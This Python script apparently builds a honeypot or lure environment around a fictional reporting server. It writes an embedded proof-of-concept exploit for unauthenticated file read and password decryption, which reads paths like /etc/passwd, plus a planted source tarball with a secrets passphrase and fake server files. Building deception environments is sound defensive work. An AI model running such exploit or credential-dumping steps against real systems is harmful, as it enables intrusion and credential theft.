#!/usr/bin/env python3
"""Round-2 L2 "poc" lure artifacts -> ../site (web-served), ../vfs (files the fake export
renderer can "read"), ../srvconf.json (server-side secrets). Pure file generation: nothing
shipped is executed here. Needs out/astersig.abi3.so + out/_vault.abi3.so (compile.sh) and
keys.json (mkobf.py). The crypto below mirrors astersig.c / vault.c (server side + build only)."""
import base64
import gzip
import hashlib
import hmac
import io
import json
import os
import shutil
import tarfile
import textwrap
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.environ.get("POC_OUT") or os.path.join(HERE, "..")      # staging build: POC_OUT=../stg
SITE, VFS = os.path.join(ROOT, "site"), os.path.join(ROOT, "vfs")
K = json.load(open(os.path.join(HERE, "keys.json")))
VER, BUILD, IID = "5.4.2", "5420.117", K["instance_id"]
MTIME = time.mktime(time.strptime("2026-10-14 17:48:02", "%Y-%m-%d %H:%M:%S"))


def d(s):
    return textwrap.dedent(s).lstrip("\n")


def H(k, *m):
    h = hmac.new(k, digestmod=hashlib.sha256)
    for x in m:
        h.update(x)
    return h.digest()


def xor(key, nonce, data):
    ks = b"".join(H(key, nonce, i.to_bytes(4, "big")) for i in range(len(data) // 32 + 1))
    return bytes(a ^ b for a, b in zip(data, ks))


def enc_v2(plain):
    """ENC(v2:...) for aster.properties (astersig.unwrap)"""
    kc = H(bytes.fromhex(K["vck"]), b"aster-config|", IID.encode())
    ke, km = H(kc, b"enc"), H(kc, b"mac")
    nonce = os.urandom(16)
    ct = xor(ke, nonce, plain.encode())
    return "ENC(v2:%s)" % base64.b64encode(nonce + H(km, nonce, ct)[:16] + ct).decode()


def okenc2(plain, passphrase):
    """config/secrets.enc (osterkai_common._vault.decrypt)"""
    k = H(bytes.fromhex(K["pepper"]), passphrase.encode())
    ke, km = H(k, b"okenc2/enc"), H(k, b"okenc2/mac")
    nonce = os.urandom(16)
    ct = xor(ke, nonce, plain.encode())
    return b"OKENC2\0" + nonce + H(km, nonce, ct)[:16] + ct


def write(base, path, content, mode=0o644, mtime=MTIME):
    path = os.path.join(base, path)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as f:
        f.write(content.encode() if isinstance(content, str) else content)
    os.chmod(path, mode)
    os.utime(path, (mtime, mtime))


def targz(files, prefix):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz", format=tarfile.PAX_FORMAT) as t:
        dirs = set()
        for rel in files:
            parts = rel.split("/")[:-1]
            for i in range(1, len(parts) + 1):
                dirs.add("/".join(parts[:i]))
        for dd in sorted(dirs | {""}):
            ti = tarfile.TarInfo((prefix + "/" + dd).rstrip("/"))
            ti.type, ti.mode, ti.mtime, ti.uname, ti.gname = tarfile.DIRTYPE, 0o755, MTIME, "deploy", "deploy"
            t.addfile(ti)
        for rel in sorted(files):
            content, mode = files[rel]
            data = content.encode() if isinstance(content, str) else content
            ti = tarfile.TarInfo(prefix + "/" + rel)
            ti.size, ti.mode, ti.mtime, ti.uname, ti.gname = len(data), mode, MTIME, "deploy", "deploy"
            t.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


# --------------------------------------------------------------------------- (a) advisory PoC + helper
POC = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
#
# ASTER-SA-2026-07 - Aster Insight Server <= 5.4.2
# Unauthenticated arbitrary file read via the scheduled-export renderer
#
# Author   : k4rst3n (2026-09-29)
# Vendor   : Asterwerk GmbH (advisory ASTER-SA-2026-07, fixed in 5.4.3, CVE requested)
# Tested   : 5.3.4, 5.4.1, 5.4.2 (Debian 12 appliance + docker image)
#
# /api/v1/export/render is meant for the internal report scheduler. It accepts calls
# signed with X-Aster-Signature = HMAC(instance_key, ts|METHOD|path|sha256(body)) where
# instance_key = HMAC(<vendor secret>, instance_id). The instance id is public
# (/api/v1/version) and the vendor secret is the same on every installation (it is
# baked into libasterauth.so), so anyone can sign scheduler requests. The renderer
# resolves {% include %} with absolute paths -> read any file the 'aster' user can.
# conf/aster.properties holds the admin + DB passwords as ENC(v2:...) values, which
# are encrypted with a key derived from the same vendor secret.
#
# The signing routine and the vendor secret are NOT published in source form
# (coordinated disclosure with Asterwerk). They ship pre-compiled in astersig.abi3.so
# (linux x86_64, any CPython >= 3.8) - keep it next to this script.
#
# usage:
#   python3 aster_sa_2026_07.py -u http://<host>:8080                 # check + dump creds
#   python3 aster_sa_2026_07.py -u http://<host>:8080 -r /etc/passwd  # read a file
#   python3 aster_sa_2026_07.py -u http://<host>:8080 -t '{{ 7*7 }}'  # raw template
#
# For authorized testing only.

import argparse
import json
import os
import re
import sys
import time
import urllib.error
import urllib.request

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import astersig
except ImportError as e:  # pragma: no cover
    sys.exit("[-] astersig helper not importable (%s)\n    put astersig.abi3.so next to this script "
             "(linux x86_64, CPython >= 3.8)" % e)

BANNER = r"""
     _       _               ___   _      ___ __ ___  __     __ ____
    /_\  ___| |_ ___ _ _    / __| /_\    |_  )  \_  )/ /    /  \__  |
   / _ \(_-<  _/ -_) '_|   \__ \/ _ \    / / () / // _ \  | () |/ /
  /_/ \_\__/\__\___|_|     |___/_/ \_\  /___\__/___\___/   \__//_/
            ASTER-SA-2026-07  export renderer file read   by k4rst3n
"""
FIXED = (5, 4, 3)
RENDER = "/api/v1/export/render"
CONF = "/opt/aster/conf/aster.properties"
UA = "Mozilla/5.0 (X11; Linux x86_64) AsterScheduler/5.4"


def http(url, data=None, headers=None, timeout=15):
    h = {"User-Agent": UA, "Accept": "application/json"}
    h.update(headers or {})
    r = urllib.request.Request(url, data=data, headers=h, method="POST" if data is not None else "GET")
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def version(base):
    code, body = http(base + "/api/v1/version")
    try:
        return json.loads(body) if code == 200 else {}
    except ValueError:
        return {}


def render(base, iid, template):
    body = json.dumps({"template": template, "format": "text", "locale": "en"}).encode()
    ts = int(time.time())
    sig = astersig.sign(iid, ts, "POST", RENDER, body)
    code, resp = http(base + RENDER, body, {"Content-Type": "application/json", "X-Aster-Instance": iid,
                                           "X-Aster-Timestamp": str(ts), "X-Aster-Signature": sig})
    try:
        j = json.loads(resp)
    except ValueError:
        j = {"error": resp[:200]}
    return code, j


def read_file(base, iid, path):
    return render(base, iid, '{%% include "%s" %%}' % path)


def main():
    ap = argparse.ArgumentParser(description="ASTER-SA-2026-07 Aster Insight Server <= 5.4.2 file read")
    ap.add_argument("-u", "--url", required=True, help="base url, e.g. http://<host>:8080")
    ap.add_argument("-r", "--read", help="file to read")
    ap.add_argument("-t", "--template", help="render a raw template (signed)")
    ap.add_argument("-i", "--instance", help="instance id (default: from /api/v1/version)")
    ap.add_argument("--force", action="store_true", help="skip the version check")
    a = ap.parse_args()
    base = a.url.rstrip("/")
    print(BANNER)
    print("[*] target: %s" % base)
    info = version(base)
    iid = a.instance or info.get("instanceId")
    ver = info.get("version", "?")
    print("[*] %s %s (build %s), instance %s" % (info.get("product", "Aster Insight Server"), ver,
                                                info.get("build", "?"), iid))
    m = re.match(r"(\d+)\.(\d+)\.(\d+)", ver)
    if m and tuple(map(int, m.groups())) >= FIXED and not a.force:
        sys.exit("[-] %s is patched (>= 5.4.3)" % ver)
    if not iid:
        sys.exit("[-] no instance id (pass -i)")
    print("[*] signing scheduler requests with the libasterauth vendor key (astersig %s)" % astersig.__version__)
    if a.template:
        code, j = render(base, iid, a.template)
        print(j.get("output", j) if code == 200 else "[-] HTTP %s %s" % (code, j))
        return
    path = a.read or CONF
    code, j = read_file(base, iid, path)
    if code != 200:
        sys.exit("[-] HTTP %s: %s" % (code, j.get("error", j)))
    out = j.get("output", "")
    print("[+] renderer accepted the signed request - %s:\n" % path)
    print(out)
    if a.read:
        return
    enc = re.findall(r"^([\w.]+)\s*=\s*(ENC\(v2:[^)]*\))", out, re.M)
    if enc:
        print("[+] decrypted ENC(v2) values:")
        for k, v in enc:
            try:
                print("    %-28s %s" % (k, astersig.unwrap(iid, v)))
            except ValueError as e:
                print("    %-28s <%s>" % (k, e))


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
'''


def build_poc():
    write(SITE, "backup/sec-review-2026-10/aster_sa_2026_07.py", POC, 0o755)
    with open(os.path.join(HERE, "out", "astersig.abi3.so"), "rb") as f:
        write(SITE, "backup/sec-review-2026-10/astersig.abi3.so", f.read(), 0o755)
    write(SITE, "backup/sec-review-2026-10/README.txt", d(f"""
    SEC-REVIEW 2026-10  --  Aster Insight Server (reports box, ok-reports-01)
    =========================================================================

    Advisory : Asterwerk ASTER-SA-2026-07 - pre-auth file read in the export renderer
               (static scheduler signing secret), CVSS 8.6, fixed in 5.4.3
    Our ver  : {VER} (build {BUILD})  -> AFFECTED
    PoC      : aster_sa_2026_07.py + astersig.abi3.so  (researcher's PoC; the .so holds
               the signing routine, the vendor secret is not published)

    2026-10-09  jw   ran the PoC against staging: dumps conf/aster.properties, the ENC()
                     admin + DB passwords decrypt fine -> full admin on the reporting UI
    2026-10-09  jw   mitigation: nginx deny for /api/v1/export/ from outside
                     -> NOT applied on prod yet (vhost still points straight at :8080)
    2026-10-14  mk   upgrade to 5.4.3 needs the plugin rebuild (see ../src-2026-10-14.tar.gz),
                     scheduled for the maintenance window 2026-12-06
    2026-10-14  mk   TODO remove this folder from /backup after the window !!!
    """))


# --------------------------------------------------------------------------- (b) leaked plugin source
def build_src():
    f = {}
    ck = K["config_key"]
    f["README.md"] = (d("""
    # osterkai-reports

    Custom report plugins and datasources for our Aster Insight Server (reports box,
    `reports.osterkai.internal`). Deployed as an Aster plugin bundle.

    ## Local dev

        python3 -m venv .venv && . .venv/bin/activate
        pip install -r requirements.txt       # includes libs/osterkai-common (editable)
        python3 manage.py check

    ## Secrets

    Service credentials live encrypted in `config/secrets.enc` (OKENC2, the same container
    format the Aster plugin runtime uses; native code in `libs/osterkai-common`). The
    passphrase is `ASTER_CONFIG_KEY` (`.env` locally, vault on the box).

        python3 tools/decrypt_config.py        # KEY=VALUE
        python3 manage.py dumpsecrets          # json
        scripts/migrate.sh --print-dsn         # just the DB url
    """), 0o644)
    f[".env"] = (d(f"""
    # local dev - DO NOT COMMIT
    ASTER_URL=http://reports.osterkai.internal:8080
    ASTER_CONFIG_KEY={ck}
    OK_ENV=staging
    """), 0o600)
    f[".gitignore"] = (".env\n.venv/\ndist/\n__pycache__/\n*.pyc\n", 0o644)
    f["requirements.txt"] = (d("""
    requests==2.32.3
    PyYAML==6.0.2
    psycopg2-binary==2.9.9
    -e ./libs/osterkai-common
    """), 0o644)
    f["setup.py"] = (d("""
    from setuptools import find_packages, setup

    setup(
        name="osterkai-reports",
        version="1.8.0",
        packages=find_packages(exclude=["tests", "libs"]),
        install_requires=["requests>=2.31", "PyYAML>=6.0"],
        entry_points={"aster.plugins": [
            "shipment_delays = osterkai_reports.plugins.shipment_delays:Plugin",
            "carrier_scorecard = osterkai_reports.plugins.carrier_scorecard:Plugin",
        ]},
    )
    """), 0o644)
    f["libs/osterkai-common/setup.py"] = (d("""
    from setuptools import setup

    setup(name="osterkai-common", version="2.0.3", packages=["osterkai_common"],
          package_data={"osterkai_common": ["_vault.abi3.so"]})
    """), 0o644)
    f["libs/osterkai-common/osterkai_common/__init__.py"] = (d('''
    """Shared helpers for Osterkai services (lane codes, carrier ids, secrets container)."""
    LANES = {"HAM-ROT": "Hamburg - Rotterdam", "HAM-GDN": "Hamburg - Gdansk", "BRV-ANR": "Bremerhaven - Antwerp"}
    '''), 0o644)
    f["libs/osterkai-common/osterkai_common/vault.py"] = (d('''
    """osterkai_common.vault - read config/secrets.enc (OKENC2 container).

    KDF and cipher live in the native _vault module, shared with the Aster plugin
    runtime on the reports box (source: platform/okcrypt, PLAT-17). The passphrase is
    ASTER_CONFIG_KEY (environment, or the project's .env).

        python3 -m osterkai_common.vault [--app NAME] [--file PATH] dump | dsn | get KEY
    """
    import argparse
    import json
    import os
    import sys

    from . import _vault

    DEFAULT = os.path.join("config", "secrets.enc")


    def project_root(start=None):
        p = os.path.abspath(start or os.getcwd())
        while True:
            if os.path.exists(os.path.join(p, DEFAULT)):
                return p
            if os.path.dirname(p) == p:
                return os.path.abspath(start or os.getcwd())
            p = os.path.dirname(p)


    def passphrase(root):
        k = os.environ.get("ASTER_CONFIG_KEY")
        env = os.path.join(root, ".env")
        if not k and os.path.exists(env):
            for line in open(env):
                if line.startswith("ASTER_CONFIG_KEY="):
                    k = line.split("=", 1)[1].strip()
        if not k:
            raise SystemExit("ASTER_CONFIG_KEY not set (env or .env)")
        return k


    def load(path=None, key=None, app="cli"):
        """decrypt and parse config/secrets.enc -> dict"""
        root = project_root(os.path.dirname(path) if path else None)
        path = path or os.path.join(root, DEFAULT)
        with open(path, "rb") as f:
            plain = _vault.decrypt(f.read(), key or passphrase(root), app).decode()
        out = {}
        for line in plain.splitlines():
            if line.strip() and not line.startswith("#") and "=" in line:
                k, v = line.split("=", 1)
                out[k.strip()] = v.strip()
        return out


    def main(argv=None):
        ap = argparse.ArgumentParser(prog="osterkai_common.vault")
        ap.add_argument("--app", default="cli")
        ap.add_argument("--file")
        ap.add_argument("cmd", choices=["dump", "dsn", "get"])
        ap.add_argument("key", nargs="?")
        a = ap.parse_args(argv)
        s = load(a.file, app=a.app)
        if a.cmd == "dump":
            print(json.dumps(s, indent=2))
        elif a.cmd == "dsn":
            print(s["ASTER_DB_URL"])
        else:
            print(s[a.key])


    if __name__ == "__main__":
        main()
    '''), 0o644)
    with open(os.path.join(HERE, "out", "_vault.abi3.so"), "rb") as fh:
        f["libs/osterkai-common/osterkai_common/_vault.abi3.so"] = (fh.read(), 0o755)
    f["tools/decrypt_config.py"] = (d('''
    #!/usr/bin/env python3
    """Print config/secrets.enc decrypted (KEY=VALUE).

    usage: python3 tools/decrypt_config.py [path/to/secrets.enc]
    passphrase: $ASTER_CONFIG_KEY or ASTER_CONFIG_KEY= in the project's .env
    """
    import os
    import sys

    ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    sys.path.insert(0, os.path.join(ROOT, "libs", "osterkai-common"))

    from osterkai_common import vault  # noqa: E402


    def main():
        path = sys.argv[1] if len(sys.argv) > 1 else os.path.join(ROOT, "config", "secrets.enc")
        for k, v in vault.load(path, app="decrypt_config").items():
            print("%s=%s" % (k, v))


    if __name__ == "__main__":
        main()
    '''), 0o755)
    f["manage.py"] = (d('''
    #!/usr/bin/env python3
    """osterkai-reports management.

        python3 manage.py check          # config + Aster API reachability
        python3 manage.py dumpsecrets    # decrypted config/secrets.enc as json (oncall)
        python3 manage.py bundle         # build dist/osterkai-reports-<rev>.tgz
    """
    import json
    import os
    import sys
    import tarfile
    import time

    ROOT = os.path.dirname(os.path.abspath(__file__))
    sys.path.insert(0, os.path.join(ROOT, "libs", "osterkai-common"))


    def secrets():
        from osterkai_common import vault
        return vault.load(os.path.join(ROOT, "config", "secrets.enc"), app="manage")


    def cmd_check():
        import urllib.request
        url = os.environ.get("ASTER_URL", "http://reports.osterkai.internal:8080")
        s = secrets()
        print("secrets ok:", ", ".join(sorted(s)))
        try:
            print("aster:", urllib.request.urlopen(url + "/api/v1/version", timeout=5).read().decode())
        except OSError as e:
            print("aster unreachable:", e)


    def cmd_dumpsecrets():
        print(json.dumps(secrets(), indent=2))


    def cmd_bundle():
        os.makedirs(os.path.join(ROOT, "dist"), exist_ok=True)
        out = os.path.join(ROOT, "dist", "osterkai-reports-%s.tgz" % time.strftime("%Y%m%d"))
        with tarfile.open(out, "w:gz") as t:
            t.add(os.path.join(ROOT, "osterkai_reports"), "osterkai_reports")
            t.add(os.path.join(ROOT, "config", "aster.yml"), "config/aster.yml")
        print(out)


    if __name__ == "__main__":
        cmds = {"check": cmd_check, "dumpsecrets": cmd_dumpsecrets, "bundle": cmd_bundle}
        if len(sys.argv) < 2 or sys.argv[1] not in cmds:
            sys.exit(__doc__)
        cmds[sys.argv[1]]()
    '''), 0o755)
    f["scripts/migrate.sh"] = (d('''
    #!/bin/sh
    # apply sql/*.sql to the Aster reporting database
    #   scripts/migrate.sh [--dry-run] [--print-dsn]
    set -eu
    ROOT=$(cd "$(dirname "$0")/.." && pwd)
    DRY=0 PRINT=0
    for a in "$@"; do
    	case $a in
    	--dry-run) DRY=1 ;;
    	--print-dsn) PRINT=1 ;;
    	-h|--help) sed -n 2,3p "$0"; exit 0 ;;
    	esac
    done
    DSN=$(cd "$ROOT" && PYTHONPATH="$ROOT/libs/osterkai-common" python3 -m osterkai_common.vault --app migrate dsn)
    if [ "$PRINT" = 1 ]; then
    	echo "$DSN"
    	exit 0
    fi
    for f in "$ROOT"/sql/*.sql; do
    	echo "-> $(basename "$f")"
    	[ "$DRY" = 1 ] || psql "$DSN" -v ON_ERROR_STOP=1 -q -f "$f"
    done
    '''), 0o755)
    f["sql/001_report_views.sql"] = (d("""
    CREATE OR REPLACE VIEW rpt_shipment_delays AS
      SELECT lane, avg(extract(epoch FROM delivered_at - eta)/3600) AS delay_h
      FROM shipments WHERE delivered_at > now() - interval '30 days' GROUP BY lane;
    """), 0o644)
    f["osterkai_reports/__init__.py"] = ('__version__ = "1.8.0"\n', 0o644)
    f["osterkai_reports/plugins/__init__.py"] = ("", 0o644)
    f["osterkai_reports/plugins/shipment_delays.py"] = (d('''
    class Plugin:
        name = "shipment_delays"
        template = "reports/shipment_delays.j2"
        sql = "SELECT * FROM rpt_shipment_delays"
    '''), 0o644)
    f["osterkai_reports/plugins/carrier_scorecard.py"] = (d('''
    class Plugin:
        name = "carrier_scorecard"
        template = "reports/carrier_scorecard.j2"
        sql = "SELECT carrier_id, count(*) FILTER (WHERE on_time) * 100.0 / count(*) AS pct FROM shipments GROUP BY 1"
    '''), 0o644)
    f["config/aster.yml"] = (d("""
    aster_url: http://reports.osterkai.internal:8080
    aster_api: /api/v1
    plugin_bundle: osterkai-reports
    service_account: svc-reports      # password + token in secrets.enc
    db_url: null                      # ASTER_DB_URL from secrets.enc
    """), 0o644)
    secrets_plain = d(f"""
    # osterkai-reports service secrets (OKENC2). edit: python3 -m osterkai_common.vault ...
    ASTER_DB_URL=postgresql://okr_rw:{K['nh_db_password']}@db01.osterkai.internal:5432/aster
    SVC_REPORTS_USER={K['svc_user']}
    SVC_REPORTS_PASSWORD={K['svc_password']}
    SVC_REPORTS_TOKEN={K['svc_token']}
    SMTP_RELAY_HOST=smtp.osterkai.internal
    SMTP_RELAY_PASSWORD={K['nh_smtp_password']}
    """)
    f["config/secrets.enc"] = (okenc2(secrets_plain, ck), 0o600)
    f["tests/test_plugins.py"] = (d("""
    from osterkai_reports.plugins.shipment_delays import Plugin


    def test_plugin_name():
        assert Plugin.name == "shipment_delays"
    """), 0o644)
    f["Dockerfile"] = (d("""
    FROM registry.osterkai.internal/base/python:3.12-slim
    WORKDIR /srv/osterkai-reports
    COPY . .
    RUN pip install --no-cache-dir -r requirements.txt && pip install --no-cache-dir -e .
    CMD ["python3", "manage.py", "check"]
    """), 0o644)
    write(SITE, "backup/src-2026-10-14.tar.gz", targz(f, "osterkai-reports"))


# --------------------------------------------------------------------------- (c) server-side files
def build_vfs():
    props = d(f"""
    # Aster Insight Server {VER} - instance configuration
    # generated by aster-setup 2025-03-03, edited by jw
    aster.instance.id={IID}
    aster.instance.name=ok-reports-01
    aster.http.port=8080
    aster.http.publicUrl=http://reports.osterkai.internal:8080
    aster.db.url=jdbc:postgresql://db01.osterkai.internal:5432/aster
    aster.db.user=aster_rw
    aster.db.password={enc_v2(K['db_password'])}
    aster.admin.user={K['admin_user']}
    aster.admin.password={enc_v2(K['admin_password'])}
    aster.smtp.host=smtp.osterkai.internal
    aster.smtp.user=aster
    aster.smtp.password={enc_v2(K['smtp_password'])}
    aster.export.anonymousPreview=false
    aster.export.scheduler.enabled=true
    aster.plugins.dir=/opt/aster/plugins
    aster.crypto.provider=libasterauth
    """)
    files = {
        "/opt/aster/conf/aster.properties": props,
        "/etc/hostname": "ok-reports-01\n",
        "/opt/aster/VERSION": f"{VER} build {BUILD}\n",
        "/etc/os-release": 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nNAME="Debian GNU/Linux"\nVERSION_ID="12"\n'
                           'VERSION="12 (bookworm)"\nVERSION_CODENAME=bookworm\nID=debian\n',
        "/etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
                       "bin:x:2:2:bin:/bin:/usr/sbin/nologin\nsys:x:3:3:sys:/dev:/usr/sbin/nologin\n"
                       "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nnobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n"
                       "postgres:x:105:111:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash\n"
                       "jw:x:1000:1000:Jonas Weber,,,:/home/jw:/bin/bash\naster:x:998:998:Aster Insight:/opt/aster:/usr/sbin/nologin\n",
        "/opt/aster/conf/logging.properties": "handlers=file\nfile.path=/opt/aster/logs/aster.log\nfile.level=INFO\n",
        "/opt/aster/logs/aster.log": "2026-11-27 00:00:01 INFO  scheduler  export 'Lane volumes Q4' queued (r-117)\n"
                                    "2026-11-27 00:00:04 INFO  render     r-117 rendered in 2841 ms (svc-reports)\n"
                                    "2026-11-27 01:10:22 WARN  auth       login failed for 'admin' from vpn-gw.osterkai.internal\n",
    }
    json.dump(files, open(os.path.join(ROOT, "vfs.json"), "w"), indent=1)
    json.dump({"vsk": K["vsk"], "instance_id": IID, "version": VER, "build": BUILD,
               "users": {K["admin_user"]: {"password": K["admin_password"], "role": "admin"},
                         K["svc_user"]: {"password": K["svc_password"], "role": "reporter"}},
               "static_tokens": {K["svc_token"]: K["svc_user"]}},
              open(os.path.join(ROOT, "srvconf.json"), "w"), indent=1)


def build_static():
    write(SITE, "static/js/aster-app.5420.min.js",
          'window.__ASTER__={product:"Aster Insight Server",version:"%s",build:"%s",edition:"Business",'
          'apiBase:"/api/v1",sso:!1};' % (VER, BUILD) +
          '!function(){"use strict";var e=document.getElementById("login");e&&e.addEventListener("submit",function(t){'
          't.preventDefault();var n=new FormData(e);fetch(window.__ASTER__.apiBase+"/auth/login",{method:"POST",'
          'headers:{"Content-Type":"application/json"},body:JSON.stringify({username:n.get("username"),password:n.get("password")})})'
          '.then(function(r){return r.json().then(function(j){r.ok?(document.cookie="aster_token="+j.token+";path=/",'
          'location.href="/dashboard"):(document.getElementById("err").textContent=j.error||"Login failed")})})})}();\n')
    write(SITE, "static/css/aster.css", d("""
    body{margin:0;font-family:Inter,Segoe UI,Arial,sans-serif;background:#0f1b2d;color:#e8edf5}
    .wrap{max-width:380px;margin:90px auto;background:#16263f;padding:30px 34px;border-radius:8px}
    h1{font-size:19px;margin:0 0 4px}.sub{color:#8aa0bf;font-size:13px;margin-bottom:20px}
    input{width:100%;box-sizing:border-box;margin:6px 0;padding:10px;border-radius:5px;border:1px solid #2b4266;background:#0f1b2d;color:#fff}
    button{width:100%;margin-top:12px;padding:10px;border:0;border-radius:5px;background:#3d8bfd;color:#fff;font-weight:600}
    #err{color:#ff7a7a;font-size:13px;min-height:16px}footer{text-align:center;color:#5d7394;font-size:12px;margin:30px 0}
    footer a{color:#7fa6e0}.doc{max-width:860px;margin:30px auto;background:#16263f;padding:20px 36px;border-radius:8px;line-height:1.55}
    pre{background:#0b1422;padding:12px;border-radius:5px;overflow-x:auto}code{color:#ffd479}
    table{border-collapse:collapse}td,th{padding:4px 12px;border-bottom:1px solid #2b4266;text-align:left}
    """))
    nightly = time.mktime(time.strptime("2026-11-26 02:00:41", "%Y-%m-%d %H:%M:%S"))
    write(SITE, "backup/db-nightly-2026-11-26.sql.gz", gzip.compress(d("""
    -- PostgreSQL database dump (aster) - TRUNCATED: dump job hit disk quota (see INC-2231)
    SET statement_timeout = 0;
    SET client_encoding = 'UTF8';
    CREATE TABLE public.aster_users (id integer NOT NULL, username text NOT NULL, pw_hash text NOT NULL, role text);
    COPY public.aster_users (id, username, pw_hash, role) FROM stdin;
    1\taster_admin\t$argon2id$v=19$m=65536,t=3,p=4$T3N0ZXJrYWlTYWx0$J8m0cQ2pNkq3Yb9yVwYg0g6w6v9cP4o2a1sZx7Hn5kE\tadmin
    """).encode(), mtime=nightly), mtime=nightly)


if __name__ == "__main__":
    for p in (SITE, VFS):
        if os.path.isdir(p):
            shutil.rmtree(p)
    build_poc()
    build_src()
    build_vfs()
    build_static()
    for root, dirs, files in os.walk(SITE):
        for dn in dirs:
            os.utime(os.path.join(root, dn), (MTIME, MTIME))
        for fn in files:
            p = os.path.join(root, fn)
            print("%8d  %s" % (os.path.getsize(p), os.path.relpath(p, SITE)))
